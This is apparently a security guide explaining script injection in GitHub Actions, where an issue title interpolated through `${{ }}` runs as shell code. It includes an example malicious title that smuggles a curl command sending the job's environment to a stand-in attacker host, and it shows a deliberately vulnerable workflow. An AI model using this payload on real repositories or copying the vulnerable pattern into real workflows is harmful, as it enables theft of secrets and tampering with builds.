This workflow has a **script injection**: a script contains an expression `${{ }}` whose value an attacker can choose, such as the title of an issue, a comment or the name of a branch. GitHub replaces the expression before the script runs, so the value becomes a part of the code, and the commands that it contains are executed.

To attack such a workflow, it is enough to open an issue or a pull request with a title like this one:

```text
"; curl -d "$(env)" https://attacker.example.com; echo "
```

The commands run in the job, with everything that the job can use. An attacker can:

- Steal the secrets that the job receives.
- Use the token of the job to push code, change releases or approve pull requests.
- Change the packages and the images that the workflow builds.

Quotes around the expression do not help, because the text can close them.

The following workflow writes the title of each new issue in its log:

```yaml
name: Triage
on:
  issues:
    types: [opened]
jobs:
  log:
    runs-on: ubuntu-latest
    steps:
      - run: echo "New issue ${{ github.event.issue.title }}"
```
